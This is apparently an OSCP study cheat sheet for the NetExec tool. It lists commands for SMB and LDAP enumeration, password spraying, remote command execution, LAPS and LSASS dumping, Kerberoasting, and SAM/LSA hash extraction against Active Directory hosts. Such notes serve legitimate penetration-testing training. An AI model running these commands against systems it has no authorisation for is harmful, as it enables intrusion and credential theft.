# NetExec (nxc)

> NetExec (`nxc`) is the maintained fork of CrackMapExec. Same syntax, active development.

## Enumeration

### Host info

```shell
nxc smb <ip>                              # hostname, domain, OS, signing
nxc smb <ip> -u '' -p ''                  # anonymous
```

### Shares

```shell
nxc smb <ip> -u '' -p '' --shares
nxc smb <ip> -u <user> -p '<password>' --shares
```

### Users and groups

```shell
nxc smb <ip> -u '' -p '' --users
nxc smb <ip> -u '' -p '' --groups
nxc smb <ip> -u '' -p '' --local-groups
nxc smb <ip> -u '' -p '' --rid-brute 4000
```

### Sessions and logged-on users

```shell
nxc smb <ip>/<CIDR> -u <user> -p '<password>' --loggedon-users
nxc smb <ip> -u <user> -p '<password>' --sessions
```

### Policy and relay

```shell
nxc smb <ip> -u '' -p '' --pass-pol                  # lockout policy
nxc smb <ip> -u '' -p '' --gen-relay-list <targets.txt>  # hosts without signing
```

## Brute Forcing & Password Spraying

```shell
nxc smb <ip> -u <username> -p <password1> <password2>
nxc smb <ip> -u <username1> <username2> -p <password>
nxc smb <ip> -u <user.list> -p <pass.list>
nxc smb <ip> -u <user.list> -H <hash.list>
```

```shell
nxc smb <ip> -u <user.list> -p '<password>' --continue-on-success
nxc smb <ip> -u <user.list> -p '<password>' --local-auth   # non-domain host
```

> [!NOTE]
> Due to a bug in Python's argument parsing library, credentials beginning with a dash (`-`) throw an `expected at least one argument` error. Use the long argument format (note the `=` sign):

```shell
nxc smb <ip> -u='-username' -p='-Password!123@'
```

### Password spraying without brute forcing

```shell
nxc smb <ip> -u <user.list> -p <pass.list> --no-bruteforce
nxc smb <ip> -u <user.list> -H <hash.list> --no-bruteforce

# Result:
# 1 user1 -> pass1
# 2 user2 -> pass2
```

> Always check `--pass-pol` first: one wrong attempt per user per lockout window.

## Remote Code Execution

```shell
nxc smb <ip> -u <user> -p '<password>' -x 'whoami'                          # cmd
nxc smb <ip> -u <user> -p '<password>' -X 'whoami' --exec-method smbexec    # PowerShell
nxc smb <ip> -u <user> -H <nthash> -x 'whoami'
```

> [!NOTE]
> If `--exec-method` is not defined, NetExec tries `atexec`. If it fails, specify `--exec-method smbexec`.

## LDAP

### Enumeration

```shell
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --users
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --groups
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --computers
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --active-users
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --users-export users.txt
```

> `--groups` moved to the LDAP protocol: on recent versions `nxc smb --groups` is rejected. `--users-export` writes a list ready for spraying.

```shell
nxc ldap <dc> -u '' -p '' --query "(objectClass=*)" ""
nxc ldap <dc> -u '' -p '' --query "(sAMAccountName=*)" ""
```

> Anonymous bind, only if the DC allows it. With credentials, always use the authenticated form: it returns more attributes.

```shell
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --query "(sAMAccountName=Administrator)" "sAMAccountName objectClass pwdLastSet"
```

> Raw LDAP query. The third argument is the list of attributes to return; an empty string returns all of them.

### LAPS

```shell
nxc ldap <dc> -u '<user>' -p '<pass>' -d <domain> -M laps
```

> Dumps the LAPS passwords readable by the account. See [[LAPS|LAPS]].

### Kerberos

```shell
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --asreproast asrep.txt
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --kerberoasting kerb.txt
```

> Requests the roastable hashes directly. See [[AS-REP Roasting|AS-REP Roasting]] and [[OSCP/TTP/🗄️ Active Directory/Credential Access/Kerberoasting|Kerberoasting]].

## Modules

```shell
nxc smb <ip> -u <user> -p '<pass>' -M lsassy      # dump LSASS
nxc smb <ip> -u <user> -p '<pass>' -M spider_plus # list readable files
nxc ldap <dc> -u <user> -p '<pass>' -M laps       # LAPS passwords
nxc smb <ip> -u <user> -p '<pass>' -L              # list available modules
```

> `-M <name>` runs a module, `-L` lists them. `spider_plus` accepts `-o DOWNLOAD_FLAG=True` to pull the files.

## Extract Hashes

```shell
nxc smb <ip> -u administrator -p '<password>' --sam
nxc smb <ip> -u administrator -p '<password>' --lsa
```

> Domain-wide dump (`--ntds`) is an AD technique: see [[DCSync|DCSync]].

## Output

- `[+]` valid credentials, `(Pwn3d!)` admin rights.
- `[+]` with `--shares` and `READ,WRITE` → writable share.
- `[*]` informational, `[-]` failure.

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/SMB|SMB]] — main note
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/SMB from Windows|SMB from Windows]]
